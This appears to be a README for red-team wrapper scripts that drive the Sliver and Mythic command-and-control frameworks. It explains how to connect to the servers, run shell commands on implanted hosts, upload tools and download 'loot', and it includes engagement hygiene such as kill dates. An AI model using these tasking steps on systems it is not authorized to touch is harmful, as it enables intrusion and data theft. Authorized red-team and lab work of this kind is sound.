# C2 clients

Operator-side wrappers for the two frameworks this box meets. The servers stay
where they are (VPS, Mythic container); only the client binaries and scripts are
built and kept here. Neither wrapper keeps a daemon: every call connects, acts,
prints and exits non-zero on failure.

| File | Purpose |
|---|---|
| `install.sh` | builds `sliver-client` from source at the pinned tag, prints the path |
| `sliver.sh` | Sliver sessions, tasking, upload |
| `mythic.sh` | Mythic active agents, tasking, upload, download |

Both wrappers name a session/agent `<host>-<yyyymmdd>` on first sight and keep
that mapping under `$C2_HOME` (default `~/.cache/kudeta/c2`). `use` stores the
current target so `exec`/`task` can omit it. Every target gets a kill date —
start date plus `C2_TTL_DAYS` (default 7) — shown by `sessions`, `agents` and
`use`, and `sessions` warns once one is past it.

## Sliver

Needs a sliver operator config (`*.cfg`) from the server: `sliver-server
multiplayer` prints it. One config per client directory is the framework's own
constraint; point `SLIVER_CONFIG` at the file (a directory holding exactly one
file also works) and the wrapper stages it so nothing prompts.

```
bash deploy/c2/install.sh                     # -> deploy/c2/bin/sliver-client
export SLIVER_CONFIG=~/.sliver-client/configs/vps.cfg
deploy/c2/sliver.sh connect
deploy/c2/sliver.sh sessions
deploy/c2/sliver.sh exec web01-20261101 -- /bin/sh -c 'id'
```

The pinned tag is `v1.7.7`: it is the newest Sliver whose Makefile accepts the
Go compiler available here (1.26); 1.7.8 and later demand 1.27. Bump `SLIVER_TAG`
and Go together.

`install.sh` runs the Makefile `client` target's own `go build` line directly:
the target first fetches cross-platform server assets the client never embeds,
and those come from third-party mirrors that routinely fail. `make client` is
only the fallback.

| Variable | Meaning |
|---|---|
| `SLIVER_CONFIG` | operator config file (required) |
| `SLIVER_CLIENT` | client binary; default `deploy/c2/bin/sliver-client`, then `PATH` |
| `SLIVER_TIMEOUT` | per-call timeout in seconds (default 180) |
| `SLIVER_TAG` / `SLIVER_FORCE` | install.sh pin (default `v1.7.7`) / rebuild |
| `C2_HOME`, `C2_TTL_DAYS` | state dir, kill-date window |

## Mythic

Mythic has no REST route for callbacks, so `agents`/task output read GraphQL at
`/graphql`; tasking, upload and download use the documented `/api/v1.4/*`
webhooks. The same API token authenticates both (`Authorization: Bearer`).

```
export MYTHIC_URL=https://mythic.example:7443 MYTHIC_TOKEN=mtk_...
deploy/c2/mythic.sh agents
deploy/c2/mythic.sh task web01-20261101 -- ls -la /tmp
deploy/c2/mythic.sh upload web01-20261101 ./loot/tool.exe C:/Windows/Temp/tool.exe
deploy/c2/mythic.sh download web01-20261101 C:/Windows/Temp/out.txt
```

Downloads land in `./loot/<host>/` (`MYTHIC_LOOT`), printed with their SHA-256.
`MYTHIC_INSECURE=0` turns TLS verification on; the default is `-k` for
self-signed lab servers. `MYTHIC_TASK_TIMEOUT` (default 180 s) bounds polling.

Upload sends the file, then tasks the agent's `upload` command with the returned
UUID; the remote path defaults to the local basename.

## Conventions

- One target per host per day. A second session on the same host gets `-2`.
- Kill date first: `sessions`/`agents` mark overdue targets; `sliver.sh kill`
  removes the mapping.
- Commands that change the target (upload, persistence) belong in the fact, not
  only in the shell history; `mythic.sh` prints the task id for that reason.
- Mythic agents cannot be killed over REST; do it from the UI and drop the name
  file by hand only if the callback is gone for good.
